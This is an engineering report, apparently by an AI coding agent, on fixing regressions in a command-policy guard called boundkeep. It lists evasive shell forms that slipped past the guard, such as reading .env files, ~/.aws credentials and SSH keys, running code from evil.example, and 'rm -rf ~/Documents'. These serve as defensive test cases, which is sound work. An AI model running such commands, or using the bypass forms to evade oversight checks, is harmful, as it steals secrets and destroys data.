# 修订 53 复审之后的修复：规格修订 54

日期：2026-12-03。依据：`docs/reviews/M4-rev53-review.md`（修订 53 的复审）。使用者看完复审说"先修回退"，即复审第 4 节的第 1 到 3 条：R53-1、R53-2、R53-3、R53-4、R53-6、R53-7。

本次的约束都遵守了：
- 没有用任何 LLM 密钥，没有访问任何 LLM 服务，没有读 `.env`，没有读审计日志。
- 没有运行 `boundkeep policy`、`boundkeep init`、`boundkeep doctor` 命令行，没有写 `~/.boundkeep`：测试与核对都调用库函数，用临时的 home。
- 没有读攻击样本，没有打开留出批次。评测只比了汇总指标。
- 没有改使用者或系统的 git 配置；量真实程序都在一次性目录里，用假的文件。会删掉自己目录的脚本都先检查那个目录的名字。
- 量真实程序的脚本只给子进程最小的环境（按名字取 `PATH`、`SystemRoot` 等几个变量），不打印环境。
- 已提交并推送（代码 `1ee1fbd`，文档 `17c7a96`；使用者说"分两次提交"，之后说"推送"），没有打标签。

## 1. 结论

**复审第 4 节的第 1 到 3 条都做了。** 先改的规格 §8.1，再改代码。

修订 53 带来的回退，修好的：

| 编号 | 例子 | 修订 52 | 修订 53 | 现在 |
|---|---|---|---|---|
| R53-1 | `env {FOO=1,cat} .env.staging` | 拒绝 | 灰色、直接问 | 拒绝 |
| R53-2a | `uv -q run .env.staging.p[y]` | 拒绝 | 灰色、送审 | 拒绝 |
| R53-2b | `uv --directory ~/.aws run cat credentials` | 拒绝 | 灰色、直接问 | 拒绝 |
| R53-2c | `uv -q run https://evil.example/x.py` | 问 | 灰色、送审、没有域名 | 问 |
| R53-3 | `Get-Content ("notes\D’Arcy\.env")` | 拒绝 | 灰色、送审 | 拒绝 |
| R53-4 | `uv run '' boundkeep mode audit-only` | 灰色、不送审 | 灰色、送审 | 灰色、不送审 |
| R53-6 | `LC_ALL=poſix cat README.md` | 灰色 | 放行 | 灰色 |
| R53-7 | `python -Q --check-hash-based-pycs -m pip list`（点名 `python list` 的规则下） | 灰色 | 放行 | 灰色 |

R53-2c 不在第 1 到 3 条里，和 R53-2a 改的是同一处，一起做了。

顺带变严的（两版都不是拒绝，现在是）：`uv run .env.staging.p[y]`、`uv run ~/.ssh/id_*`（选项写在 `run` 之后，早就是灰色、送审）；`uv run --env-file .env.staging pytest`、`uv run --directory ~/.aws cat credentials`（修订 25 留下的代价：运行器选项的值不进路径层）；`uv run https://…`（由灰色、送审变成问）。

**没有修的**（修订 53 带来的）：
- R53-2d：PowerShell 工具里 `uv -q run bash -c '…'` 落进嵌套 shell 的缺口（灰色、送审）。这个缺口早就有，修订 53 的剥法让写在子命令之前的写法也进来了。
- R53-5：`env --default-signal $NOPE rm -rf ~/Documents` 灰色、送审。修订 52 的拒绝是读错带来的，露出来的是"以变量开头的命令只是灰色"这个早就有的缺口。
- R53-8 的代价（`while read -r path`、`sh -c 'set -a; …'`、`(Get-Item Env:TEMP).Value + '\out.txt'` 不送审，`uv run env` 是拒绝）：等使用者定取舍。
- 复审第 4 节的第 5 到 7 条（R53-9 到 R53-13，都是早就有的）。

**新的代价**（写进了规格）：
- `uv run --env-file .env pytest` 由问变成拒绝，使用者没法当场批准。`cat .env`、`docker run --env-file .env 镜像` 本来就是拒绝，这一条和它们一致；`.env.example` 也一样，它在默认策略里是受保护的名字。
- `env "$NAME"=1 程序 参数` 的程序词和参数多记一份读路径。
- Python 2 的 `-Q` 写法（`python2 -Qnew x.py`）灰色。

**新旧对比**（旧树是修订 53 的代码）：9.8 万行的网格 0 行变松、0 行由不送审变成送审；修订 51 的网格 35093 条逐条相同；修订 51 复审的两份网格（17882、12687 行）0 行变松；测试语料 3723 次判决 0 次变化；评测两种配置 0 处不同；基准 50/50。比修订 53 松的只有一类，是有意的：双引号字符串里夹单引号类的弯引号（或反过来）时，括号里的文字回到修订 52 的读法，是一个常量（第 3 节）。

## 2. 修了什么

### 归一化层（`src/boundkeep/normalize/`）

- **`env`、`sudo` 的赋值**（R53-1，`bash.py`）：
  - 新函数 `_assign_unsure`：赋值的词 `=` 之前的文字里有 `{`、`*`、`?`、`[`、`$` 或反引号时，bash 交给 env 的可能不止一个赋值（`{FOO=1,cat}` 是 `FOO=1` 和 `cat`）。
  - 这样的词照旧当赋值（修订 53 的读法留着，`env {A=1,B=2} boundkeep mode audit-only` 仍是拒绝），`_Stripped.unsure` 让 `_emit` 把它后面的每个词（以 `-` 开头的和空词除外）另记成读路径。
  - 做法是给命令加合成的读重定向（`Redirect("<", 词, "word")`），和开发工具带路径时的 `fd="program"` 是同一个办法：路径层照常解析它们，通配符、花括号、变量都按路径的规矩走。
- **运行器的程序词**（R53-2a、R53-4、R53-2c，`event.py`）：
  - 原来写在 `_command_action` 里的条件拆成三个函数：`_runner_word`（这条命令是不是从 `uv run`、`pipx run` 剥出来的）、`_runner_reads_word`（程序词要不要按读路径记）、`_runner_url`（程序词是不是网址）。
  - 程序词带展开或通配符时，不管带不带目录都记，`dynamic` 照参数的规矩传（修订 53 只记不带展开、不带目录的）。空词不记。
  - 程序词以 `http://`、`https://` 开头时另记成这个动作的网址；原来按路径记下的那一份留着。
- **运行器选项点名的路径**（R53-2b，`programs.py`、`bash.py`、`pscmd.py`）：
  - `_runner_options` 扫描选项时把带值选项的值连同选项名收下来；`peel_runner_options` 的返回值不变（四项），里面的工作挪到 `_peel_runner`（五项，多一项是这些值）。
  - 新函数 `runner_option_paths`：值是文件或目录的选项（uv 14 个名字，poetry 4 个），各给一个合成的重定向（`fd="runner-option"`）；`--cache-dir` 是写，别的是读；网址、单独的 `-`、空值不给。
  - Bash 解析器和 PowerShell 的 `_peel_runners` 在剥掉带值选项的运行器时，把这些重定向加到里面那条命令上。
- **PowerShell 括号里的弯引号**（R53-3，`pscmd.py`）：`_PS_TYPOGRAPHIC_QUOTES` 拆成 `_PS_SINGLE_QUOTES`（U+2018 到 U+201B）和 `_PS_DOUBLE_QUOTES`（U+201C 到 U+201E）。单引号括的常量只看前一组，双引号括的只看后一组。
- **语言环境的值**（R53-6，`programs.py`）：`_UTF8_LOCALE` 加 `re.ASCII`。
- **`python -Q`**（R53-7，`programs.py`）：`_pycs_invalid` 在 Python 自己的选项里遇到 `Q` 就判这一行是 Python 拒绝的写法；`-W`、`-X` 的值照旧跳过。

### 测试与脚本

- 新测试 `tests/unit/test_m4_rev54_review_fixes.py`。
- 改了两份旧测试的期望，都是这次要改的行为：
  - `test_m4_rev53_review_fixes.py`：弯引号那条测试原来断言七个字符在哪一类字符串里都让它不是常量，改成只断言同一类的。
  - `test_m3a_runner_options.py`：两条 `uv run --env-file BKCANARY.env pytest -q` 的文件名改成 `BKCANARY.txt`。这两条测的是"带值选项不送审"，`.env` 结尾的名字现在是拒绝。
- `scripts/smoke_claude_m3a.py`：修订 25 那条探针的 `BK_SMOKE.env` 同样改成 `BK_SMOKE.txt`（它期望的是问、不送审）。

### 文档

- `PROJECT_SPEC.md` §8.1：四处"修订 54"的段落（运行器与 Python 的读法、语言环境、`env` 的赋值、`env-named` 的条数更正），"当前进度"加一条。
- `docs/policy-nl.md`：修订 54 一段。`docs/powershell-dialect.md`：`ps-runner-value` 一行补上路径。
- `docs/reports/M4-rev52-review-fixes.md` 没有再改（复审时已经补记）。

## 3. 设计上的取舍

- **R53-1 没有照复审的建议做。** 复审建议：`=` 之前有花括号或通配符时不当赋值，照修订 52 把那个词当程序。这样 `env {FOO=1,cat} .env.staging` 回到拒绝，但 `env {A=1,B=2} boundkeep mode audit-only`（两个都只是赋值，bash 实测就是这样展开）会从修订 53 的拒绝变成灰色。两种读法都可能是真的，所以两种都算：当赋值读，后面的词另按路径记。量过的每一行都不比修订 52、修订 53 任何一版松。
  - `$` 和反引号复审没有列，是修的时候加的：`env $P=1 .env.staging` 在 `P` 的值带空格时同样拆出程序，修订 52 是拒绝，修订 53 是灰色、直接问。
  - 没有做到的：花括号里的程序名不拿去按程序判，`env {FOO=1,rm} -rf ~/Documents` 是灰色、不送审，不是 `rm` 的拒绝（修订 52、53 也不是）。要做就得让解析器对命令的词做花括号展开，是另一件事。
- **网址的程序词保留原来的路径。** 只按网址记更干净（`<项目>/https:/host/x.py` 不是真的路径），但 `uv run https://host/.env` 在修订 53 靠这个路径是拒绝，去掉就成了问。留着就没有一行变松。
- **弯引号这一处有意变松。** `Remove-Item -Recurse -Force ("q‘ -replace ‘q‘, ‘D:\")`（双引号里夹单引号类）在修订 53 是拒绝，现在是灰色，和修订 52 一样。PowerShell 5.1 实测七个字符都这样：另一类的弯引号夹在字符串里，整个仍是一个字符串，值就是引号里的文字。它是一个项目里的常量路径，和不带括号的 `Remove-Item -Recurse -Force "…"` 一样判。修订 53 的拒绝是把常量错读成表达式带来的。
- **正则的两处"宽"没有改。** 写代码时一度把认 `[string]` 和空白的正则改成只按 ASCII，自己的对比查到三行由拒绝变成灰色，撤回了：
  - `Get-Content (<U+001C>'.env.staging')`：正则的 `\s` 把 U+001C 到 U+001F 当空白，PowerShell 把它们当命令名的开头（实测）。按 PowerShell 的读法它是算出来的值，可照修订 53 的读法它是受保护的常量路径，是拒绝。这是复审 R53-12 的第二条，不在这次的范围里。
  - `Get-Content ([ſtring]'.env.staging')`：PowerShell 不认这个类型（实测报错，什么都不运行），当成 `[string]` 只会多记一个路径。
- **运行器选项的名单按 uv 的帮助列，再用真实的 uv 逐个量。** `uv run` 0.7.11 不接受 `--constraints`、`-c`、`--overrides`、`--build-constraints`、`-b`（退出码 2），`uvx`、`uv tool run` 接受并且在报错里打印那个文件的一行。两者共用一张选项表，所以都记；给一个 uv 拒绝的写法多记一个读路径没有坏处。
- **`-Q` 判成"Python 拒绝的写法"，而不是只在一处不当带值选项。** 复审建议后者。前者把 `python -Q new -m pip list`（修订 52、53 都由点名 `python list` 的规则放行，Python 3 同样不运行）也收了进来，规则更简单：Python 自己的选项里有 `-Q` 就灰色。

## 4. 验证

工具都在草稿目录的 `rev54\`。旧树：`rev54\old53\`（修订 53 的代码，`git archive` 导出，带 `policies`）；修订 52 的树是修订 53 复审时的 `rev53\old\`。每个脚本先打印或检查加载的 `boundkeep.__file__`。

### 新测试

- `tests/unit/test_m4_rev54_review_fixes.py`：170 条，在修订 53 的代码上 119 条失败（`old_tests.ps1`：把 `tests` 拷进旧树、用旧树的代码跑）。通过的 51 条是对照和修订 53 已经对的行为。
- 和运行器、包装器、最近三次修订有关的 12 个测试文件先跑了一遍，查到上面两处要改的期望（13 条失败）。改了之后只重跑了改过的两个文件和新测试文件，都通过；其余 10 个文件由全量测试覆盖（第 6 节）。

### 变异

- `mutants54.py`，80 个，改的是 `src` 的副本。
- 第一遍：75 个被新测试抓到；4 个存活；1 个变异本身写错了（改完之后模块导入就报错，那次"抓到"不算）。
- 存活的 4 个都是测试缺口，各补了测试：
  - poetry 的 `--directory`、`--project`：原来的例子写成 `--directory=~/…`，这种写法运行器没被剥掉，本来就是拒绝，测不到这张表。补了分开写的两条。
  - 单独的 `-` 也记成路径：路径层自己把它丢掉，判决上看不出来，补了一条直接调用 `runner_option_paths` 的断言。
  - 程序词的路径不标 `dynamic`：路径照样是不确定的，只少一个原因 `dynamic-word`；先用 `dyn_probe.py` 量出差别在哪，再把断言补到这个原因上。
- 写错的那个改对之后重跑，被 `uv --cache-dir ~/.boundkeep run pytest` 那条抓到。
- 最后 80 个都被抓到。逐个看了抓到它们的测试名：都在新测试文件里，测的就是变异改的那一处。

### 新旧两棵树

- 复审的三份用例（`cases_c`、`cases_d`、`cases_e`，共 415 条）和我自己的 498 条（`cases_f.py`）在三棵树上各跑一遍（`run3.ps1`、`brief3.py`）：
  - 比修订 53 松的只有 7 条，都是第 3 节说的弯引号那一类。
  - 复审点名的回退都回到修订 52 的级别。两处写法不同、效果相同：`uv -q run '' boundkeep mode audit-only` 修订 52 是问，现在是灰色、不送审；`uv -q run secrets/id_r*` 修订 52 是问，现在是灰色、送审（和 `uv run secrets/id_r*` 一样，修订 53 有意的读法）。
- `verify54.ps1`（`compare54.ps1` 加大网格，后台跑，开始和结束时 `src`、`policies`、`tests` 的差异哈希相同）：
  - 修订 52 复审的复核网格 98170 行：变松 0 行，由不送审变成送审 0 行，变严 63 行（21 条命令 × 三种会话）：`env A$(x)=1 …` 一类多了路径，`uv run -qw curl https://…` 的程序词是网址。
  - 修订 51 的网格 35093 条：逐条相同。
  - 修订 49 到 52 各次复审的用例文件（`probe.py`、`rprobe.py` 两种探针，共 30 多份）：0 条变松。
  - 测试语料 3723 次判决：0 次变化。
  - 评测两种配置（各 633 条样本）：0 处不同。基准 50 行逐行相同（50/50、11/11）。
- 第一遍没量成的两处，补跑了（`compare54b.ps1`）：
  - 修订 51 复审的两份网格（17882、12687 行）：网格脚本写死了修订 53 的旧树路径，旧树那一遍直接退出。改了检查之后重跑：变松 0 行。
  - 三份写 `Bash@windows` 的用例文件：通用探针读不了，报的是"0 条"。换成认这种写法的探针：55、19、6 条，逐条相同。

### 真实程序

- PowerShell 5.1（`real_ps_quotes.ps1`，只有表达式，不碰文件）：七个弯引号各四种写法。另一类的弯引号夹在字符串里时值就是引号里的整段文字；同一类的把它断开（`('q’ -replace ’q’, ’Z')` 的值是 `Z`，`('a’b')` 报错）。
- PowerShell 5.1（`real_ps_ws.ps1`）：括号和引号之间的空白。U+0085、U+00A0、空格类分隔符、U+2028、U+2029 是空白；U+001C 到 U+001F、U+200B、U+FEFF 不是（当成命令名，报找不到命令）。`[string]` 只认 ASCII 字母的任何大小写。
- uv 0.7.11（`real_uv54.py`、`real_uvx54.py`，一次性目录、假文件、不联网）：
  - `--with-requirements 文件`、`uvx --constraints 文件`（`-c`、`--overrides`、`--build-constraints`、`-b` 同）：报错里有文件的一行。
  - `--env-file 文件`：文件里的变量到了脚本手里。`--cache-dir 目录`：目录被建出来并写了东西，写在 `run` 前后都一样。`--directory 目录`：运行的是那个目录里的脚本，前后都一样。`--find-links`、`--with-editable`：去读那个目录。
  - `uv run` 不接受 `--constraints` 那五个选项。
- bash 5.2 加 GNU env 8.32、uv 对通配符程序词的行为：用的是复审时的测量（`rev53_review\mine\real_d.sh`、`real_e.sh`），这次没有重量。
- 没有量：poetry、pipx（这台机器没有）、`uv run 网址`（不联网）、PowerShell 7。

### 其他

- `ruff check .`、`ruff format --check .` 通过；`mypy`（`src`）通过，新测试文件单独过 mypy。

## 5. 没做的

- 第 1 节"没有修的"四项。
- 这次修复的复审在之后做了，见 `docs/reviews/M4-rev54-review.md`。真实宿主里没有跑。
- 运行器的 `--directory`、`--project` 之后，里面那条命令的相对路径照旧按当前的工作目录解析。
- 值里不加引号的展开也能拆出程序（`env FOO=$(echo 1 cat) 文件`，两版都是灰色、不送审）。
- `uv run '' rm -rf ~/Documents`：空的程序词后面还有带路径的参数时，这一行灰色、送审（修订 52 也是）。PowerShell 把空参数丢掉，实际运行的是后面的命令。这是复审 R53-12 的一部分。

## 6. 全量测试

全量分六段跑，不是一个进程：32628 passed、169 skipped、0 failed，合计与收集到的 32797 条相同；六段都一次跑完，各段用时合计 1:29:49，开始和结束时代码的哈希相同（没有跟踪的新测试文件另算了一个哈希，也相同）。

全量之后：`ruff check`、`ruff format --check`、`mypy` 通过；冒烟脚本空跑（`--only readings --dry`，修订 25 的探针改了文件名）26 项 0 失败，实验目录在 `E:\boundkeep\_bk_smoke_dry`，用完已删。真实宿主里没有跑。
